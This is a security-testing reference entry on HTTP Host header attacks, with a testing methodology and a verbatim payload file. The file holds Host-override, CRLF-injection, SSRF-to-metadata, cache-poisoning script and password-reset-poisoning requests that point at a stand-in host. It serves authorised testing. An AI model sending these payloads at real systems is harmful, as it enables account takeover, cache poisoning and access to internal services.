<!-- status: done -->
## WEB-HUNT-46 · Host Header Attacks {#web-hunt-46}

> **Source — OWASP-Hunting v1.0.2** · repo category `Host-Header-Attacks` · group *Config & design*. Imported verbatim: description, attack vectors, testing approach and **all payload files** (payloads unmodified). [OWASP-Hunting]
>
> **SRB topic:** [WEB-SRV-05 · HTTP Host Header Attacks](#web-srv-05)

### In plain English [SRB]
The app trusts the attacker-controlled `Host` (or `X-Forwarded-Host`), poisoning reset links, cache keys, or routing.

### Description
Applications and intermediaries often trust the `Host` header, or related headers such as `X-Forwarded-Host`, to build absolute URLs, route requests, select virtual hosts and make cache keys. When the value is attacker-controlled, the result can be password-reset poisoning, web cache poisoning, routing to internal virtual hosts, SSRF through reverse proxies, and authentication or access-control bypass.

### Common Attack Vectors
- Password reset and email-verification links built from the request host
- Absolute URLs in redirects, canonical tags, `<base>` elements and generated scripts
- Duplicate or overridden host headers (`Host`, `X-Forwarded-Host`, `X-Host`, `Forwarded`)
- Absolute-form request lines that disagree with the `Host` header
- Virtual-host routing to admin, staging or internal applications
- Reverse proxies that forward the request line to an upstream chosen from the host
- Host-based cache keys and CORS or CSRF origin checks

### Testing Approach
Use a host you control (an OAST domain) so any outbound link or DNS/HTTP interaction is attributable. Change one header at a time and diff the response and any email sent to a test account. For reset poisoning, trigger the reset for your own account and inspect the link in the delivered email, not just the HTTP response. Test duplicate headers, absolute-URL request lines and port or path suffixes on the host. For routing issues, enumerate virtual hosts with candidates from certificates and DNS. Keep cache tests on a unique cache key or a fixture you own.

### References
- [PortSwigger: HTTP Host header attacks](https://portswigger.net/web-security/host-header)
- [OWASP WSTG: Testing for Host Header Injection](https://owasp.org/www-project-web-security-testing-guide/)
- [RFC 9110: HTTP Semantics, Host and :authority](https://www.rfc-editor.org/rfc/rfc9110.html)

### Payload files — imported verbatim [OWASP-Hunting]

<details class="payloads"><summary><code>host-header-payloads.txt</code> — 107 lines [OWASP-Hunting]</summary>

~~~~text
# Host Header Attack Payloads
# Header and request-line fragments for a proxy. Replace example.test hosts with systems you control.

# Direct Host replacement
Host: oast.example.test
Host: oast.example.test:80
Host: oast.example.test:443
Host: app.example.test.oast.example.test
Host: oast.example.test/app.example.test
Host: oast.example.test#app.example.test
Host: oast.example.test?app.example.test
Host: app.example.test@oast.example.test
Host: app.example.test:@oast.example.test
Host: app.example.test:80@oast.example.test
Host: oast.example.test%00.app.example.test
Host: oast.example.test%0d%0aX-Injected: host-marker
Host: app.example.test:oast.example.test
Host: app.example.test:80:80
Host: [::1]
Host: 169.254.169.254
Host: internal.example.test
Host: admin.example.test
Host: staging.example.test

# Port-based injection (value reflected into a link: https://app.example.test:<injected>/)
Host: app.example.test:80"><a href="//oast.example.test">host-port-marker</a>
Host: app.example.test:'"><script>document.title='host-xss-marker'</script>
Host: app.example.test:80/../../

# Override headers (send alongside the real Host header)
X-Forwarded-Host: oast.example.test
X-Forwarded-Server: oast.example.test
X-Forwarded-Proto: https
X-Forwarded-Port: 1337
X-Forwarded-Scheme: nothttps
X-Host: oast.example.test
X-HTTP-Host-Override: oast.example.test
X-Original-Host: oast.example.test
X-Rewrite-Url: /admin
Forwarded: host=oast.example.test
Forwarded: for=127.0.0.1;host=oast.example.test;proto=https
Forwarded: by=127.0.0.1;host=oast.example.test
True-Client-IP: 127.0.0.1
X-Cluster-Client-IP: 127.0.0.1
CF-Connecting-IP: 127.0.0.1
Via: 1.1 oast.example.test
Referer: https://oast.example.test/

# Duplicate Host headers (two Host lines in a proxy; observe which one the application and the front end each use)
GET / HTTP/1.1\r\nHost: app.example.test\r\nHost: oast.example.test\r\n\r\n
GET / HTTP/1.1\r\nHost: oast.example.test\r\nHost: app.example.test\r\n\r\n

# Indented or folded Host line (obsolete line folding some servers still tolerate)
GET / HTTP/1.1\r\nHost: app.example.test\r\n Host: oast.example.test\r\n\r\n

# Absolute-form request lines (the request line and Host disagree)
GET https://app.example.test/ HTTP/1.1\r\nHost: oast.example.test\r\n\r\n
GET https://oast.example.test/ HTTP/1.1\r\nHost: app.example.test\r\n\r\n
GET http://oast.example.test/ HTTP/1.1\r\nHost: app.example.test\r\n\r\n
GET @oast.example.test/ HTTP/1.1\r\nHost: app.example.test\r\n\r\n
GET //oast.example.test/ HTTP/1.1\r\nHost: app.example.test\r\n\r\n

# Reverse-proxy routing / SSRF through the request line (the proxy may forward to the host in the path)
GET http://169.254.169.254/latest/meta-data/ HTTP/1.1\r\nHost: app.example.test\r\n\r\n
GET http://127.0.0.1:8080/ HTTP/1.1\r\nHost: app.example.test\r\n\r\n
GET http://internal.example.test/ HTTP/1.1\r\nHost: app.example.test\r\n\r\n

# Connection-state tests (first request validates the host, a later request on the same connection changes it)
# Request 1: GET / HTTP/1.1, Host: app.example.test, Connection: keep-alive
# Request 2: GET /admin HTTP/1.1, Host: admin.example.test, Connection: keep-alive

# Virtual-host fuzzing candidates (Host values to brute-force against the same IP; compare status, size and title)
Host: administrator.example.test
Host: intranet.example.test
Host: stage.example.test
Host: dev.example.test
Host: test.example.test
Host: qa.example.test
Host: uat.example.test
Host: beta.example.test
Host: api.example.test
Host: api-internal.example.test
Host: backend.example.test
Host: console.example.test
Host: dashboard.example.test
Host: jenkins.example.test
Host: grafana.example.test
Host: kibana.example.test
Host: gitlab.example.test
Host: vpn.example.test
Host: mail.example.test
Host: webmail.example.test
Host: old.example.test
Host: legacy.example.test
Host: preprod.example.test

# Password reset poisoning (trigger for your own test account, then inspect the emailed link)
POST /password-reset HTTP/1.1\r\nHost: oast.example.test\r\n\r\nemail=tester@example.test
POST /password-reset HTTP/1.1\r\nHost: app.example.test\r\nX-Forwarded-Host: oast.example.test\r\n\r\nemail=tester@example.test
POST /password-reset HTTP/1.1\r\nHost: app.example.test\r\nX-Forwarded-Host: oast.example.test\r\nX-Forwarded-Proto: https\r\n\r\nemail=tester@example.test

# Web cache poisoning through an unkeyed host override (use a cache buster such as ?cb=unique-token)
GET /?cb=host-cache-marker HTTP/1.1\r\nHost: app.example.test\r\nX-Forwarded-Host: oast.example.test"><script>document.title='host-cache-xss-marker'</script>\r\n\r\n

# Dangling-markup and import reflection (look for absolute URLs built from the host)
Host: app.example.test:80'><img src=//oast.example.test/h?
X-Forwarded-Host: oast.example.test/.js#
~~~~

</details>

### Sources
OWASP-Hunting v1.0.2 — repo category `Host-Header-Attacks` (README + host-header-payloads.txt), MIT-licensed. Cross-ref: WEB-SRV-05 · HTTP Host Header Attacks.
